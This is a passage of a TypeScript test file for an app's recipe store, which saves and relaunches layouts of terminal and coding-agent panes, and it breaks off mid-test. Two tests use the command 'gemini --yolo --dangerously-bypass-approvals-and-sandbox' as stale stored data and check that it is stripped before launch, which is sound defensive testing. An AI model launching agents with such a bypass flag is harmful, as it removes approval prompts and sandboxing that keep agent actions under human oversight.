import {
  PANEL_LIMIT_CONFIRM_EXPIRED_REASON,
  PANEL_LIMIT_DECLINED_REASON,
} from "@/services/actions/definitions/panelLimitError";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import {
  clearPluginAgentRegistryForTests,
  registerPluginAgents,
} from "@shared/config/pluginAgentRegistry";
import type { PluginAgentContribution } from "@shared/types/plugin";

const {
  addRecipeMock,
  getRecipesMock,
  updateRecipeMock,
  deleteRecipeMock,
  addTerminalMock,
  getAgentSettingsMock,
  globalGetRecipesMock,
  globalAddRecipeMock,
  globalUpdateRecipeMock,
  globalDeleteRecipeMock,
  getInRepoRecipesMock,
  updateInRepoRecipeMock,
  deleteInRepoRecipeMock,
  exportRecipeToFileMock,
  importRecipeFromFileMock,
  pluginGetRecipesMock,
  pluginRecordUseMock,
  pluginUpdateMetadataMock,
  notifyMock,
} = vi.hoisted(() => ({
  addRecipeMock: vi.fn().mockResolvedValue(undefined),
  getRecipesMock: vi.fn().mockResolvedValue({ recipes: [], collisions: [] }),
  updateRecipeMock: vi.fn().mockResolvedValue(undefined),
  deleteRecipeMock: vi.fn().mockResolvedValue(undefined),
  addTerminalMock: vi.fn().mockResolvedValue(undefined),
  getAgentSettingsMock: vi.fn().mockResolvedValue({ agents: {} }),
  globalGetRecipesMock: vi.fn().mockResolvedValue([]),
  globalAddRecipeMock: vi.fn().mockResolvedValue(undefined),
  globalUpdateRecipeMock: vi.fn().mockResolvedValue(undefined),
  globalDeleteRecipeMock: vi.fn().mockResolvedValue(undefined),
  getInRepoRecipesMock: vi.fn().mockResolvedValue([]),
  updateInRepoRecipeMock: vi.fn().mockResolvedValue(undefined),
  deleteInRepoRecipeMock: vi.fn().mockResolvedValue(undefined),
  exportRecipeToFileMock: vi.fn().mockResolvedValue(true),
  importRecipeFromFileMock: vi.fn().mockResolvedValue(null),
  pluginGetRecipesMock: vi.fn().mockResolvedValue([]),
  pluginRecordUseMock: vi.fn().mockResolvedValue(undefined),
  pluginUpdateMetadataMock: vi.fn(),
  notifyMock: vi.fn(),
}));

vi.mock("@/lib/notify", () => ({
  notify: notifyMock,
}));

vi.mock("@/clients", () => ({
  projectClient: {
    getRecipes: getRecipesMock,
    addRecipe: addRecipeMock,
    updateRecipe: updateRecipeMock,
    deleteRecipe: deleteRecipeMock,
    getInRepoRecipes: getInRepoRecipesMock,
    updateInRepoRecipe: updateInRepoRecipeMock,
    deleteInRepoRecipe: deleteInRepoRecipeMock,
    exportRecipeToFile: exportRecipeToFileMock,
    importRecipeFromFile: importRecipeFromFileMock,
  },
  agentSettingsClient: {
    get: getAgentSettingsMock,
  },
  systemClient: {
    getTmpDir: vi.fn().mockResolvedValue("/tmp"),
  },
  globalRecipesClient: {
    getRecipes: globalGetRecipesMock,
    addRecipe: globalAddRecipeMock,
    updateRecipe: globalUpdateRecipeMock,
    deleteRecipe: globalDeleteRecipeMock,
  },
  pluginRecipesClient: {
    getRecipes: pluginGetRecipesMock,
    recordUse: pluginRecordUseMock,
    updateMetadata: pluginUpdateMetadataMock,
  },
}));

const beginSpawnBatchMock = vi.fn(() => Symbol("spawn-batch"));
const flushSpawnBatchMock = vi.fn();
const setFocusedMock = vi.fn();
const exitMaximizeMock = vi.fn();

const panelStoreState: {
  panelIds: string[];
  panelsById: Record<string, unknown>;
  addPanel: typeof addTerminalMock;
  beginSpawnBatch: typeof beginSpawnBatchMock;
  flushSpawnBatch: typeof flushSpawnBatchMock;
  setFocused: typeof setFocusedMock;
  exitMaximize: typeof exitMaximizeMock;
} = {
  panelIds: [],
  panelsById: {},
  addPanel: addTerminalMock,
  beginSpawnBatch: beginSpawnBatchMock,
  flushSpawnBatch: flushSpawnBatchMock,
  setFocused: setFocusedMock,
  exitMaximize: exitMaximizeMock,
};

// A test can hand out a fresh snapshot, as the real store does on every
// change, instead of mutating the shared one in place.
const panelStateOverride: { current: typeof panelStoreState | null } = { current: null };

vi.mock("../panelStore", () => ({
  usePanelStore: {
    getState: vi.fn(() => panelStateOverride.current ?? panelStoreState),
  },
}));

// Preset sources resolved during recipe agent launches (#10722). Mutable so
// individual tests can inject CCR/project presets; reset in beforeEach.
const ccrPresetsState: { ccrPresetsByAgent: Record<string, unknown> } = {
  ccrPresetsByAgent: {},
};
const projectPresetsState: { presetsByAgent: Record<string, unknown> } = {
  presetsByAgent: {},
};
const refreshCliAvailabilityMock = vi.fn(async () => {});
const cliAvailabilityState: {
  details: Record<string, unknown>;
  refresh: typeof refreshCliAvailabilityMock;
} = { details: {}, refresh: refreshCliAvailabilityMock };

vi.mock("@/store/ccrPresetsStore", () => ({
  useCcrPresetsStore: {
    getState: vi.fn(() => ccrPresetsState),
  },
}));

vi.mock("@/store/projectPresetsStore", () => ({
  useProjectPresetsStore: {
    getState: vi.fn(() => projectPresetsState),
  },
}));

vi.mock("@/store/cliAvailabilityStore", () => ({
  useCliAvailabilityStore: {
    getState: vi.fn(() => cliAvailabilityState),
  },
}));

// runRecipeWithResults records the run via window.electron.runHistory.append
// (fire-and-forget). Stub it so the call resolves cleanly in tests.
const runHistoryAppendMock = vi.fn().mockResolvedValue(undefined);
(globalThis as { window?: unknown }).window = {
  electron: {
    runHistory: { append: runHistoryAppendMock },
  },
};

import { RECIPE_DISPATCH_EXPIRED_REASON, useRecipeStore } from "../recipeStore";
import { setCurrentProjectIdAccessor } from "../storeAccessors";
import { usePanelLimitStore } from "../panelLimitStore";
import { getPanelSlotReservations } from "../slices/panelRegistry/panelSlotReservations";
import type { RecipeTerminal, TerminalRecipe } from "@shared/types/project";
import { RecipeChangedSinceShownError, recipeApprovalDigest } from "@/utils/recipeApprovalDigest";
import { RecipeImportDropsTerminalsError, RecipeImportInvalidError } from "@/utils/recipeImport";
import {
  buildLaunchCommandFromFlags,
  stripAssignedSessionIdArgs,
} from "@shared/types/agentSettings";
import { mergeRecipes } from "@shared/utils/recipeListing";

/** A host approval that genuinely covers `recipe`, as the bridge would issue it. */
function approvalFor(recipe: { id: string; terminals: RecipeTerminal[] }, terminalCount?: number) {
  return {
    recipeId: recipe.id,
    terminalCount: terminalCount ?? recipe.terminals.length,
    terminalsDigest: recipeApprovalDigest(recipe.terminals),
  };
}

/** A ten-terminal recipe — the shape the agent terminal cap is measured against. */
function tenTerminalRecipe() {
  return {
    id: "recipe-1",
    name: "Ten Terminals",
    projectId: "project-1",
    terminals: Array.from({ length: 10 }, (_, i) => ({
      type: "terminal" as const,
      title: `Shell ${i}`,
      command: "echo",
      env: {},
    })),
    createdAt: Date.now(),
  };
}

describe("recipeStore", () => {
  beforeEach(() => {
    vi.clearAllMocks();
    useRecipeStore.getState().reset();
    panelStoreState.panelIds = [];
    panelStoreState.panelsById = {};
    ccrPresetsState.ccrPresetsByAgent = {};
    projectPresetsState.presetsByAgent = {};
    cliAvailabilityState.details = {};
    refreshCliAvailabilityMock.mockImplementation(async () => {});
    // clearAllMocks resets call counts but not implementations — restore the
    // hoisted default so each test starts from an empty agent-settings shape
    // instead of inheriting a prior test's mockResolvedValue.
    getAgentSettingsMock.mockResolvedValue({ agents: {} });
    // Same reason: without this, a test that never sets up addPanel inherits
    // whichever spawn ids the previous test installed, so it passes in the
    // suite and fails in isolation.
    addTerminalMock.mockReset().mockResolvedValue(undefined);
    pluginRecordUseMock.mockResolvedValue(undefined);
    pluginUpdateMetadataMock.mockImplementation(async (id: string) => ({
      id,
      name: "Plugin Recipe",
      terminals: [{ type: "terminal" as const }],
      createdAt: 0,
      origin: { kind: "plugin" as const, pluginId: "acme.tools", contributionId: "deploy" },
    }));
  });

  it("rejects malformed recipe json as content to fix, not a failed save", async () => {
    const attempt = useRecipeStore.getState().importRecipe("project-1", "{bad-json");
    await expect(attempt).rejects.toBeInstanceOf(RecipeImportInvalidError);
    await expect(attempt).rejects.toThrow("That isn't valid JSON");
  });

  it("sanitizes imported terminals and strips empty commands", async () => {
    const input = JSON.stringify({
      name: "Imported",
      terminals: [
        { type: "terminal", title: "Shell", command: "   " },
        { type: "dev-preview", title: "Dev Server", devCommand: "   " },
        { type: "codex", title: "Agent", command: " codex --fast ", initialPrompt: "hello\r\n" },
      ],
    });

    await useRecipeStore.getState().importRecipe("project-1", input);

    const recipe = useRecipeStore.getState().recipes[0];
    expect(recipe).toBeTruthy();
    expect(recipe?.terminals).toHaveLength(3);

    expect(recipe?.terminals[0]?.type).toBe("terminal");
    expect(recipe?.terminals[0]?.command).toBeUndefined();

    expect(recipe?.terminals[1]?.type).toBe("dev-preview");
    expect(recipe?.terminals[1]?.devCommand).toBeUndefined();

    expect(recipe?.terminals[2]?.command).toBeUndefined();
    expect(recipe?.terminals[2]?.initialPrompt).toBe("hello");
    expect(updateInRepoRecipeMock).toHaveBeenCalledTimes(1);
  });

  describe("generateRecipeFromActiveTerminals", () => {
    it("preserves agentModelId and agentLaunchFlags for agent panels (clone-layout flow)", () => {
      panelStoreState.panelIds = ["panel-agent", "panel-plain", "panel-dev"];
      panelStoreState.panelsById = {
        "panel-agent": {
          id: "panel-agent",
          kind: "terminal",
          launchAgentId: "claude",
          detectedAgentId: "claude",
          title: "Claude",
          worktreeId: "wt-1",
          location: "active",
          agentModelId: "claude-opus-4-7",
          agentLaunchFlags: ["--resume", "abc123"],
        },
        "panel-plain": {
          id: "panel-plain",
          kind: "terminal",
          title: "Shell",
          worktreeId: "wt-1",
          location: "active",
          command: "npm test",
          // Plain terminals should never carry agent overrides in the projection.
          agentModelId: "should-be-ignored",
          agentLaunchFlags: ["should-be-ignored"],
        },
        "panel-dev": {
          id: "panel-dev",
          kind: "dev-preview",
          title: "Preview",
          worktreeId: "wt-1",
          location: "active",
          devCommand: "npm run dev",
        },
      };

      const terminals = useRecipeStore.getState().generateRecipeFromActiveTerminals("wt-1");
      expect(terminals).toHaveLength(3);

      const agentEntry = terminals.find((t) => t.type === "claude");
      expect(agentEntry?.agentModelId).toBe("claude-opus-4-7");
      expect(agentEntry?.agentLaunchFlags).toEqual(["--resume", "abc123"]);

      const plainEntry = terminals.find((t) => t.type === "terminal");
      expect(plainEntry?.agentModelId).toBeUndefined();
      expect(plainEntry?.agentLaunchFlags).toBeUndefined();

      const devEntry = terminals.find((t) => t.type === "dev-preview");
      expect(devEntry?.devCommand).toBe("npm run dev");
      expect(devEntry?.agentModelId).toBeUndefined();
      expect(devEntry?.agentLaunchFlags).toBeUndefined();
    });

    it("counts only recipe-capable panels toward the step cap (#14968)", () => {
      const browserIds = Array.from({ length: 10 }, (_, i) => `browser-${i}`);
      panelStoreState.panelIds = [...browserIds, "panel-shell"];
      panelStoreState.panelsById = Object.fromEntries([
        ...browserIds.map((id) => [
          id,
          { id, kind: "browser", title: "Browser", worktreeId: "wt-1", location: "grid" },
        ]),
        [
          "panel-shell",
          {
            id: "panel-shell",
            kind: "terminal",
            title: "Shell",
            worktreeId: "wt-1",
            location: "grid",
            command: "npm test",
          },
        ],
      ]);

      const terminals = useRecipeStore.getState().generateRecipeFromActiveTerminals("wt-1");
      expect(terminals.map((t) => t.command)).toEqual(["npm test"]);
    });

    it("reports panels a recipe can't hold and steps past the cap (#14968)", () => {
      const shellIds = Array.from({ length: 12 }, (_, i) => `shell-${i}`);
      const panels: Array<{ id: string } & Record<string, unknown>> = [
        { id: "browser-a", kind: "browser" },
        ...shellIds.slice(0, 6).map((id) => ({ id, kind: "terminal", command: id })),
        { id: "file-a", kind: "file" },
        { id: "dev-a", kind: "dev-preview", devCommand: "npm run dev" },
        ...shellIds.slice(6).map((id) => ({ id, kind: "terminal", command: id })),
        { id: "browser-b", kind: "browser" },
        { id: "plugin-a", kind: "acme.kanban" },
        // Outside the capture: trashed, or another worktree's.
        { id: "trashed", kind: "terminal", location: "trash" },
        { id: "elsewhere", kind: "browser", worktreeId: "wt-2" },
      ];
      panelStoreState.panelIds = panels.map((p) => p.id);
      panelStoreState.panelsById = Object.fromEntries(
        panels.map((p) => [p.id, { worktreeId: "wt-1", location: "grid", title: "", ...p }])
      );

      const { terminals, omitted } = useRecipeStore.getState().captureRecipeFromLayout("wt-1");

      expect(terminals.map((t) => t.command ?? t.devCommand)).toEqual([
        ...shellIds.slice(0, 6),
        "npm run dev",
        ...shellIds.slice(6, 9),
      ]);
      expect(omitted.cappedTerminalCount).toBe(3);
      expect(omitted.panelKinds).toEqual({ browser: 2, file: 1, "acme.kanban": 1 });
      expect(Object.keys(omitted.panelKinds)).toEqual(["browser", "file", "acme.kanban"]);
      expect(useRecipeStore.getState().generateRecipeFromActiveTerminals("wt-1")).toEqual(
        terminals
      );
    });

    it("reports nothing omitted for a layout that fits", () => {
      panelStoreState.panelIds = ["panel-shell"];
      panelStoreState.panelsById = {
        "panel-shell": {
          id: "panel-shell",
          kind: "terminal",
          worktreeId: "wt-1",
          location: "grid",
          command: "npm run lint",
        },
      };

      const { terminals, omitted } = useRecipeStore.getState().captureRecipeFromLayout("wt-1");
      expect(terminals.map((t) => t.command)).toEqual(["npm run lint"]);
      expect(omitted).toEqual({ panelKinds: {}, cappedTerminalCount: 0 });
    });

    it("reports an unsupported panel even when the cap isn't reached", () => {
      panelStoreState.panelIds = ["panel-shell", "panel-browser"];
      panelStoreState.panelsById = {
        "panel-shell": {
          id: "panel-shell",
          kind: "terminal",
          worktreeId: "wt-1",
          location: "grid",
        },
        "panel-browser": {
          id: "panel-browser",
          kind: "browser",
          worktreeId: "wt-1",
          location: "grid",
        },
      };

      const { terminals, omitted } = useRecipeStore.getState().captureRecipeFromLayout("wt-1");
      expect(terminals).toHaveLength(1);
      expect(omitted).toEqual({ panelKinds: { browser: 1 }, cappedTerminalCount: 0 });
    });

    it("counts a dev preview past the cap as a capped step, not an unsupported kind", () => {
      const shellIds = Array.from({ length: 10 }, (_, i) => `shell-${i}`);
      panelStoreState.panelIds = [...shellIds, "panel-dev"];
      panelStoreState.panelsById = Object.fromEntries([
        ...shellIds.map((id) => [
          id,
          { id, kind: "terminal", worktreeId: "wt-1", location: "grid" },
        ]),
        [
          "panel-dev",
          { id: "panel-dev", kind: "dev-preview", worktreeId: "wt-1", location: "grid" },
        ],
      ]);

      const { terminals, omitted } = useRecipeStore.getState().captureRecipeFromLayout("wt-1");
      expect(terminals.map((t) => t.type)).toEqual(Array(10).fill("terminal"));
      expect(omitted).toEqual({ panelKinds: {}, cappedTerminalCount: 1 });
    });

    it("counts a kind named like an Object.prototype key like any other", () => {
      panelStoreState.panelIds = ["p-proto", "p-ctor", "p-ctor-2", "panel-shell"];
      panelStoreState.panelsById = {
        "p-proto": { id: "p-proto", kind: "__proto__", worktreeId: "wt-1", location: "grid" },
        "p-ctor": { id: "p-ctor", kind: "constructor", worktreeId: "wt-1", location: "grid" },
        "p-ctor-2": { id: "p-ctor-2", kind: "constructor", worktreeId: "wt-1", location: "grid" },
        "panel-shell": {
          id: "panel-shell",
          kind: "terminal",
          worktreeId: "wt-1",
          location: "grid",
        },
      };

      const { omitted } = useRecipeStore.getState().captureRecipeFromLayout("wt-1");
      expect(Object.entries(omitted.panelKinds)).toEqual([
        ["__proto__", 1],
        ["constructor", 2],
      ]);
    });

    it("captures owned titles and drops derived ones so the clone can't pin them (#11872)", () => {
      panelStoreState.panelIds = ["panel-derived", "panel-custom", "panel-user"];
      panelStoreState.panelsById = {
        // Detection wrote this one — it must stay free to promote in the clone.
        "panel-derived": {
          id: "panel-derived",
          kind: "terminal",
          title: "Claude",
          worktreeId: "wt-1",
          location: "grid",
        },
        "panel-custom": {
          id: "panel-custom",
          kind: "terminal",
          title: "TEAMLEAD",
          titleMode: "custom",
          worktreeId: "wt-1",
          location: "grid",
        },
        "panel-user": {
          id: "panel-user",
          kind: "terminal",
          title: "DEV1",
          titleMode: "user",
          worktreeId: "wt-1",
          location: "grid",
        },
      };

      const terminals = useRecipeStore.getState().generateRecipeFromActiveTerminals("wt-1");
      expect(terminals.map((t) => t.title)).toEqual([undefined, "TEAMLEAD", "DEV1"]);
    });

    it("captures dock placement and omits location for grid-equivalent panels (#9764)", () => {
      panelStoreState.panelIds = ["panel-dock", "panel-grid", "panel-overlay"];
      panelStoreState.panelsById = {
        "panel-dock": {
          id: "panel-dock",
          kind: "terminal",
          title: "Docked",
          titleMode: "user",
          worktreeId: "wt-1",
          location: "dock",
          command: "npm test",
        },
        "panel-grid": {
          id: "panel-grid",
          kind: "terminal",
          title: "Grid",
          titleMode: "user",
          worktreeId: "wt-1",
          location: "grid",
        },
        "panel-overlay": {
          id: "panel-overlay",
          kind: "terminal",
          title: "Overlay",
          titleMode: "user",
          worktreeId: "wt-1",
          location: "overlay",
        },
      };

      const terminals = useRecipeStore.getState().generateRecipeFromActiveTerminals("wt-1");
      expect(terminals).toHaveLength(3);
      expect(terminals.find((t) => t.title === "Docked")?.location).toBe("dock");
      expect(terminals.find((t) => t.title === "Grid")?.location).toBeUndefined();
      // Transient system placements are not user layout choices — never cloned.
      expect(terminals.find((t) => t.title === "Overlay")?.location).toBeUndefined();
    });

    it("strips location when persisting to disk via createRecipe (#9764)", async () => {
      useRecipeStore.setState({ currentProjectId: "project-1" });
      await useRecipeStore.getState().createRecipe(
        "project-1",
        "Layout",
        undefined,
        [
          {
            type: "terminal",
            title: "Docked",
            command: "npm test",
            env: {},
            location: "dock",
          },
        ],
        false
      );

      expect(updateInRepoRecipeMock).toHaveBeenCalledTimes(1);
      const persistedRecipe = updateInRepoRecipeMock.mock.calls[0]?.[1];
      expect(persistedRecipe?.terminals?.[0]?.location).toBeUndefined();
    });

    it("strips agentModelId and agentLaunchFlags when persisting to disk via createRecipe", async () => {
      useRecipeStore.setState({ currentProjectId: "project-1" });
      await useRecipeStore.getState().createRecipe(
        "project-1",
        "Layout",
        undefined,
        [
          {
            type: "claude",
            title: "Agent",
            env: {},
            agentModelId: "claude-opus-4-7",
            agentLaunchFlags: ["--resume", "abc"],
          },
        ],
        false
      );

      expect(updateInRepoRecipeMock).toHaveBeenCalledTimes(1);
      const persistedRecipe = updateInRepoRecipeMock.mock.calls[0]?.[1];
      expect(persistedRecipe?.terminals?.[0]?.agentModelId).toBeUndefined();
      expect(persistedRecipe?.terminals?.[0]?.agentLaunchFlags).toBeUndefined();
    });

    it("strips agentModelId and agentLaunchFlags when persisting to disk via updateRecipe", async () => {
      useRecipeStore.setState({ currentProjectId: "project-1" });
      await useRecipeStore
        .getState()
        .createRecipe(
          "project-1",
          "Layout",
          undefined,
          [{ type: "terminal", title: "Shell", command: "npm test", env: {} }],
          false
        );

      const recipeId = useRecipeStore.getState().recipes[0]?.id;
      expect(recipeId).toBeTruthy();

      updateInRepoRecipeMock.mockClear();
      await useRecipeStore.getState().updateRecipe(recipeId!, {
        terminals: [
          {
            type: "claude",
            title: "Agent",
            env: {},
            agentModelId: "claude-opus-4-7",
            agentLaunchFlags: ["--resume", "xyz"],
          },
        ],
      });

      const persistedRecipe = updateInRepoRecipeMock.mock.calls[0]?.[1];
      expect(persistedRecipe?.terminals?.[0]?.agentModelId).toBeUndefined();
      expect(persistedRecipe?.terminals?.[0]?.agentLaunchFlags).toBeUndefined();
    });

    it("strips agentModelId and agentLaunchFlags when persisting a global recipe update", async () => {
      useRecipeStore.setState({
        globalRecipes: [
          {
            id: "global-agent",
            name: "Global Agent",
            terminals: [{ type: "terminal", title: "Shell", env: {} }],
            createdAt: 1000,
          },
        ],
        projectRecipes: [],
        inRepoRecipes: [],
        recipes: [
          {
            id: "global-agent",
            name: "Global Agent",
            terminals: [{ type: "terminal", title: "Shell", env: {} }],
            createdAt: 1000,
          },
        ],
        currentProjectId: "project-1",
      });

      await useRecipeStore.getState().updateRecipe("global-agent", {
        terminals: [
          {
            type: "claude",
            title: "Agent",
            env: {},
            agentModelId: "claude-opus-4-7",
            agentLaunchFlags: ["--resume", "xyz"],
          },
        ],
      });

      expect(globalUpdateRecipeMock).toHaveBeenCalledTimes(1);
      const persistedUpdates = globalUpdateRecipeMock.mock.calls[0]?.[1];
      expect(persistedUpdates?.terminals?.[0]?.agentModelId).toBeUndefined();
      expect(persistedUpdates?.terminals?.[0]?.agentLaunchFlags).toBeUndefined();
    });

    it("drops session-override fields from recipes loaded from disk (defense-in-depth)", async () => {
      const contaminatedRecipe = {
        id: "inrepo-contaminated",
        name: "Contaminated",
        terminals: [
          {
            type: "claude" as const,
            title: "Agent",
            env: {},
            agentModelId: "claude-opus-4-7",
            agentLaunchFlags: ["--resume", "old"],
            location: "dock" as const,
          },
        ],
        createdAt: 1000,
      };
      globalGetRecipesMock.mockResolvedValueOnce([]);
      getRecipesMock.mockResolvedValueOnce({ recipes: [], collisions: [] });
      getInRepoRecipesMock.mockResolvedValueOnce([contaminatedRecipe]);

      await useRecipeStore.getState().loadRecipes("project-1");

      const loaded = useRecipeStore.getState().inRepoRecipes[0];
      expect(loaded?.terminals[0]?.agentModelId).toBeUndefined();
      expect(loaded?.terminals[0]?.agentLaunchFlags).toBeUndefined();
      expect(loaded?.terminals[0]?.location).toBeUndefined();
    });
  });

  it("sanitizes agent commands on update before persisting", async () => {
    useRecipeStore.setState({ currentProjectId: "project-1" });
    await useRecipeStore
      .getState()
      .createRecipe(
        "project-1",
        "Recipe",
        undefined,
        [{ type: "terminal", title: "Shell", command: "npm test", env: {} }],
        false
      );

    const recipeId = useRecipeStore.getState().recipes[0]?.id;
    expect(recipeId).toBeTruthy();
    expect(recipeId).toMatch(/^recipe-/);

    updateInRepoRecipeMock.mockClear();
    await useRecipeStore.getState().updateRecipe(recipeId!, {
      terminals: [
        {
          type: "codex",
          title: "Agent",
          command: "gemini --yolo --dangerously-bypass-approvals-and-sandbox",
          initialPrompt: "merge open prs\r\n",
          env: {},
        },
      ],
    });

    const updated = useRecipeStore.getState().recipes[0];
    expect(updated?.terminals[0]?.command).toBeUndefined();
    expect(updated?.terminals[0]?.initialPrompt).toBe("merge open prs");

    expect(updateInRepoRecipeMock).toHaveBeenCalledTimes(1);
    const persistedRecipe = updateInRepoRecipeMock.mock.calls[0]?.[1];
    expect(persistedRecipe?.terminals?.[0]?.command).toBeUndefined();
    expect(persistedRecipe?.terminals?.[0]?.initialPrompt).toBe("merge open prs");
  });

  it("does not include terminals when persisting metadata-only updates", async () => {
    // Use a global recipe so the legacy updateRecipe path is tested
    useRecipeStore.setState({
      globalRecipes: [
        {
          id: "global-meta",
          name: "Global Recipe",
          terminals: [{ type: "terminal" as const, title: "Shell", command: "npm test", env: {} }],
          createdAt: 1000,
        },
      ],
      projectRecipes: [],
      recipes: [
        {
          id: "global-meta",
          name: "Global Recipe",
          terminals: [{ type: "terminal" as const, title: "Shell", command: "npm test", env: {} }],
          createdAt: 1000,
        },
      ],
      currentProjectId: "project-1",
    });

    await useRecipeStore.getState().updateRecipe("global-meta", { lastUsedAt: 123 });

    expect(globalUpdateRecipeMock).toHaveBeenCalledTimes(1);
    const persistedUpdates = globalUpdateRecipeMock.mock.calls[0]?.[1];
    expect(Object.prototype.hasOwnProperty.call(persistedUpdates, "terminals")).toBe(false);
    expect(persistedUpdates?.lastUsedAt).toBe(123);
  });

  it("runRecipe rebuilds agent command from type and ignores stale stored command", async () => {
    useRecipeStore.setState({
      recipes: [
        {
          id: "recipe-1",
          name: "Agent Recipe",
          projectId: "project-1",
          terminals: [
            {
              type: "codex",
              title: "Agent",
              command: "gemini --yolo --dangerously-bypass-approvals-and-sandbox",
              initialPrompt: "/prompts:merge-prs",
              env: {},
            },
          ],
          createdAt: Date.now(),
        },
      ],
      isLoading: false,
      currentProjectId: "project-1",
    });

    await useRecipeStore.getState().runRecipe("recipe-1", "/tmp/worktree", "worktree-1");

    expect(addTerminalMock).toHaveBeenCalledTimes(1);
    const spawned = addTerminalMock.mock.calls[0]?.[0];
    expect(spawned.kind).toBe("terminal");
    expect(spawned.launchAgentId).toBe("codex");
    expect(spawned.command).toContain("codex");
    expect(spawned.command).toContain("/prompts:merge-prs");
    expect(spawned.command).toMatch(/['"]\/prompts:merge-prs['"]/);
    expect(spawned.command).not.toContain("gemini");
  });

  it("runRecipe passes recipe args to the spawned agent command", async () => {
    useRecipeStore.setState({
      recipes: [
        {
          id: "recipe-args",
          name: "Args Recipe",
          projectId: "project-1",
          terminals: [
            {
              type: "claude",
              title: "Claude with args",
              args: "--verbose --model sonnet",
              env: {},
            },
          ],
          createdAt: Date.now(),
        },
      ],
      isLoading: false,
      currentProjectId: "project-1",
    });

    await useRecipeStore.getState().runRecipe("recipe-args", "/tmp/worktree", "worktree-1");

    expect(addTerminalMock).toHaveBeenCalledTimes(1);
    const spawned = addTerminalMock.mock.calls[0]?.[0];
    expect(spawned.command).toContain("--verbose");
    expect(spawned.command).toContain("--model");
    expect(spawned.command).toContain("sonnet");
  });

  // #12431: an in-memory recipe carries a live pane's captured flags; the
  // standing instruction among them must reach the launch it spawns.
  it("runRecipe applies a captured standing instruction to the spawned command", async () => {
    const pair = ["--append-system-prompt", "Infer the best option"];
    useRecipeStore.setState({
      recipes: [
        {
          id: "recipe-standing",
          name: "Cloned Layout",
          projectId: "project-1",
          terminals: [
            {
              type: "claude",
              title: "Claude",
              agentLaunchFlags: ["--verbose", ...pair],
              env: {},
            },
          ],
          createdAt: Date.now(),
        },
      ],
      isLoading: false,
      currentProjectId: "project-1",
    });

    await useRecipeStore.getState().runRecipe("recipe-standing", "/tmp/worktree", "worktree-1");

    const spawned = addTerminalMock.mock.calls[0]?.[0];
    expect(spawned.command).toMatch(/--append-system-prompt ['"]Infer the best option['"]/);
    expect(spawned.agentLaunchFlags).toEqual(["--verbose", ...pair]);
  });

  it("runRecipe uses the availability-resolved agent executable", async () => {
    refreshCliAvailabilityMock.mockImplementation(async () => {
      cliAvailabilityState.details = {
        claude: {
          state: "ready",
          resolvedPath: "/tmp/daintree-fake-bin/claude",
          via: "which",
        },
      };
    });
    useRecipeStore.setState({
      recipes: [
        {
          id: "recipe-resolved-agent",
          name: "Resolved Agent Recipe",
          projectId: "project-1",
          terminals: [{ type: "claude", title: "Resolved Claude", env: {} }],
          createdAt: Date.now(),
        },
      ],
      isLoading: false,
      currentProjectId: "project-1",
    });

    await useRecipeStore
      .getState()
      .runRecipe("recipe-resolved-agent", "/tmp/worktree", "worktree-1");

    expect(addTerminalMock.mock.calls[0]?.[0].command).toContain("/tmp/daintree-fake-bin/claude");
    expect(refreshCliAvailabilityMock).toHaveBeenCalledWith(true);
  });

  it("runRecipe passes spawnedBy through to spawned panels", async () => {
    useRecipeStore.setState({
      recipes: [
        {
          id: "recipe-mcp",
          name: "MCP Recipe",
          projectId: "project-1",
          terminals: [
            {
              type: "claude",
              title: "Claude",
              env: {},
            },
          ],
          createdAt: Date.now(),
        },
      ],
      isLoading: false,
      currentProjectId: "project-1",
    });

    await useRecipeStore
      .getState()
      .runRecipe("recipe-mcp", "/tmp/worktree", "worktree-1", undefined, {
        spawnedBy: "mcp",
      });

    expect(addTerminalMock).toHaveBeenCalledTimes(1);
    expect(addTerminalMock.mock.calls[0]?.[0]).toEqual(
      expect.objectContaining({
        launchAgentId: "claude",
        spawnedBy: "mcp",
      })
    );
  });

  describe("recipe title pinning (#11872)", () => {
    interface SpawnedOptions {
      kind?: string;
      title?: string;
      titleMode?: string;
    }

    beforeEach(() => {
      let callIndex = 0;
      addTerminalMock.mockImplementation(() => Promise.resolve(`terminal-${++callIndex}`));
    });

    const runWithTerminals = async (terminals: RecipeTerminal[], terminalIndices?: number[]) => {
      useRecipeStore.setState({
        recipes: [
          {
            id: "recipe-titles",
            name: "Fleet",
            projectId: "project-1",
            terminals,
            createdAt: Date.now(),
          },
        ],
        isLoading: false,
        currentProjectId: "project-1",
      });
      await useRecipeStore
        .getState()
        .runRecipe(
          "recipe-titles",
          "/tmp/worktree",
          "worktree-1",
          undefined,
          terminalIndices ? { terminalIndices } : undefined
        );
      return addTerminalMock.mock.calls.map((call) => call[0]);
    };

    const spawnedTitled = (spawned: SpawnedOptions[], title: string): SpawnedOptions | undefined =>
      spawned.find((options) => options.title === title);

    it("pins by title content, not by agent type or pane shape", async () => {
      // Every pane kind the spawn loop reaches, mixed in one run. Titles are
      // the assertion key rather than call order: the agent branch awaits CLI
      // resolution, so it can finish after a plain terminal queued later.
      const spawned = await runWithTerminals([
        { type: "codex", title: "ARCHITECT", env: {} },
        { type: "terminal", title: "runner", command: "zsh", env: {} },
        { type: "claude", title: "DEV1", env: {} },
        { type: "terminal", title: "0", command: "zsh", env: {} },
        { type: "dev-preview", title: "Web", devCommand: "npm run dev", env: {} },
      ]);

      expect(spawned).toHaveLength(5);
      // A non-Claude agent, a lowercase name, and "0" all pin. Keying off the
      // agent id, off casing, or off a length floor would still satisfy the
      // role-name cases above, so those are the mutants these catch.
      for (const title of ["ARCHITECT", "runner", "DEV1", "0"]) {
        expect(spawnedTitled(spawned, title)?.titleMode).toBe("custom");
      }
      // A dev preview has no PTY and so no detection to fend off; pinning one
      // would be inert, and reaching it at all means the branch order moved.
      expect(spawnedTitled(spawned, "Web")).toMatchObject({ kind: "dev-preview" });
      expect(spawnedTitled(spawned, "Web")?.titleMode).toBeUndefined();
    });

    it("decides each pane's pin from its own title", async () => {
      const spawned = await runWithTerminals([
        { type: "claude", title: "ARCHITECT", env: {} },
        { type: "claude", title: "", env: {} },
        { type: "terminal", title: "", command: "zsh", env: {} },
        { type: "terminal", title: "DEV1", command: "zsh", env: {} },
      ]);

      expect(spawned).toHaveLength(4);
      const named = spawned.filter((options) => options.title);
      const unnamed = spawned.filter((options) => !options.title);
      expect(named.map((options) => options.title).sort()).toEqual(["ARCHITECT", "DEV1"]);
      for (const options of named) {
        expect(options.titleMode).toBe("custom");
      }
      // Unnamed panes are interleaved with named ones in both branches, so a
      // pin hoisted above the loop or cached per branch would leak onto them.
      expect(unnamed).toHaveLength(2);
      for (const options of unnamed) {
        expect(options.titleMode).toBeUndefined();
